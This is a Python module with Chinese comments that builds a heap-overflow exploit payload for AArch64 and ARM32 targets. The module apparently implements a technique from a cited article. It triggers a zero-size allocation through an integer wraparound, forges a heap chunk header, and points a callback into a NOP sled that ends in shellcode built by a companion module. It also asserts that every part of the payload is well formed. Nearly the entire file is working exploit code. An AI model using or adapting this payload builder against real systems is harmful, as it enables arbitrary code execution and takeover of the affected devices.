"""payload 构造 (文章 §2.2/§3.2 几何 + HeapBait 滑板策略)。

AArch64: malloc(0) 最小块可用区 8 字节 → 溢出流前 8 字节留块内,
第 9 字节起为伪造 chunk 头 {prev=DPC, size=sled, magic=0x68656170}。
ARM32: 可用区 4 字节 → 第 5 字节起, 头 12 字节 {prev, size, magic}。
滑板: cb 指向 sled 区, NOP 走行吸收堆分配抖动 (文章 §3.3), 尾接 shellcode。
触发: total_length=0xFFFFFFFC → capacity=0 → malloc(0) (文章 §2.1)。
"""

import struct

HEAP_MAGIC = 0x68656170  # 'heap'
TRIGGER_LENGTH = 0xFFFFFFFC
NOP64 = 0xD503201F
NOP32 = 0xE1A00000  # ARM32 `mov r0, r0` 等价 NOP

# 结构常量 (文章 §2.2: 由分配头宽度唯一决定, 非经验参数)
A64 = {"hdr": 16, "user_min": 8, "fake_off": 8, "cb_off": 0x10, "size_q": "Q"}
A32 = {"hdr": 12, "user_min": 4, "fake_off": 4, "cb_off": 0xC, "size_q": "I"}


def fake_chunk(arch, dpc, sled_va):
    """伪造 chunk 头字节串 (前置填充 = 最小块可用区)。
    a64: 8B 填充 + prev/size/magic (各 8B); a32: 4B 填充 + prev/size/magic (各 4B)。"""
    c = A64 if arch == "a64" else A32
    fill = b"\x00" * c["fake_off"]
    q = c["size_q"]
    hdr = struct.pack(f"<{q}{q}{q}", dpc, sled_va, HEAP_MAGIC)
    return fill + hdr


def build(arch, dpc, sled_va, loop_va, freelist_head, fake_addr, sled_words=0x400):
    """构造完整 payload: {stream(溢出写入流), sled(滑板+shellcode 字), asserts 名称}。"""
    from . import shellcode as sc
    c = A64 if arch == "a64" else A32
    q = c["size_q"]
    if arch == "a64":
        code = sc.build_aarch64(dpc, loop_va, freelist_head, fake_addr)
    else:
        code = sc.build_arm32(dpc, loop_va, freelist_head, fake_addr)
    sled = [NOP64 if arch == "a64" else NOP32] * sled_words + list(code)
    stream = fake_chunk(arch, dpc, sled_va) + b"\x00" * 0x100
    p = {
        "arch": arch,
        "trigger_total_length": TRIGGER_LENGTH,
        "dpc": dpc, "sled_va": sled_va, "loop_va": loop_va,
        "freelist_head": freelist_head, "fake_addr": fake_addr,
        "fake_off": c["fake_off"], "cb_off": c["cb_off"],
        "stream": stream, "sled": sled,
        "shellcode_words": len(code),
    }
    check(p, arch)
    return p


def check(p, arch):
    """D4 结构断言: 全部通过返回 True, 任一失败 AssertionError。"""
    c = A64 if arch == "a64" else A32
    q = c["size_q"]
    stream, sled = p["stream"], p["sled"]
    assert p["fake_off"] == (8 if arch == "a64" else 4), "unexpected fake chunk offset"
    assert p["cb_off"] == (0x10 if arch == "a64" else 0xC), "unexpected callback offset"
    # 1. 溢出流前 N 字节 = 最小块可用区 (必须为零填充)
    assert stream[:c["fake_off"]] == b"\x00" * c["fake_off"], "min-block usable area not filled"
    # 2. 伪造 chunk 从第 N+1 字节起 (刚性约束, 文章 §3.2)
    prev, size, magic = struct.unpack_from(f"<{q}{q}{q}", stream, c["fake_off"])
    assert prev == p["dpc"], "fake chunk prev != dpc"
    assert size == p["sled_va"], "fake chunk size != sled va"
    assert magic == HEAP_MAGIC, "fake chunk magic"
    # 3. cb 落点在滑板内 (NOP 走行可到达 shellcode)
    sled_words = len(sled) - p["shellcode_words"]
    assert sled_words >= 0x100, "sled too small"
    nop = NOP64 if arch == "a64" else NOP32
    assert all(x == nop for x in sled[:sled_words]), "sled 内含非 NOP 指令"
    # 4. shellcode 三段齐全: 摘除 (ldr+str 对) / 清 DPC (3×str xzr) / 清结果寄存器
    if arch == "a64":
        w = sled[sled_words:]
        strs = sum(1 for x in w if (x & 0xFFC00000) == 0xF9000000 and (x & 0x1F) == 31)
        assert strs == 3, f"DPC clear xzr count {strs} != 3"
        ldr_idx = [i for i, x in enumerate(w) if (x & 0xFFC00000) == 0xF9400000]
        assert ldr_idx, "unlink ldr missing"
        movz0 = [i for i, x in enumerate(w) if (x & 0xFFE00000) == 0xD2800000 and ((x >> 5) & 0xFFFF) == 0 and (x & 0x1F) == 9]
        assert movz0, "result-reg zero missing"
        assert 0xD5033F9F in w and 0xD5033FDF in w, "dsb/isb missing"
        assert any((x & 0xFFFFFC1F) == 0xD61F0000 for x in w), "br missing"
    else:
        w = sled[sled_words:]
        # 4 条 str (dpc+0/+4/+8/+0xC) 各自独立计数: 只数总数会让 +0xC 那条把
        # 漏掉的一条掩盖掉 (>=3 且 +0xC 也在其中 → 可能只写了 3 条)
        def _str32_off(x):
            if (x & 0xFFF00000) != 0xE5800000 or ((x >> 16) & 0xF) != 13:
                return None
            return x & 0xFFF
        offs = {o for o in (_str32_off(x) for x in w) if o is not None}
        assert {0, 4, 8, 0xC} <= offs, f"arm32 dpc clear offsets {sorted(offs)} != [0,4,8,0xC]"
        assert any(_str32_off(x) == 0xC and ((x >> 12) & 0xF) == 3
                   for x in w), "arm32 callback slot +0xC not cleared"
        assert any(x == 0xE3A09000 for x in w), "r9 zero missing"
        assert any(x == 0xE12FFF1E for x in w), "bx r14 missing"
    return True


def describe(p):
    return {
        "arch": p["arch"], "trigger": hex(p["trigger_total_length"]),
        "dpc": hex(p["dpc"]), "sled_va": hex(p["sled_va"]), "loop_va": hex(p["loop_va"]),
        "freelist_head": hex(p["freelist_head"]), "fake_addr": hex(p["fake_addr"]),
        "fake_chunk_offset": p["fake_off"], "dpc_cb_offset": p["cb_off"],
        "stream_len": len(p["stream"]), "sled_words": len(p["sled"]),
        "shellcode_words": p["shellcode_words"],
        "stream_head_hex": p["stream"][:32].hex(),
    }
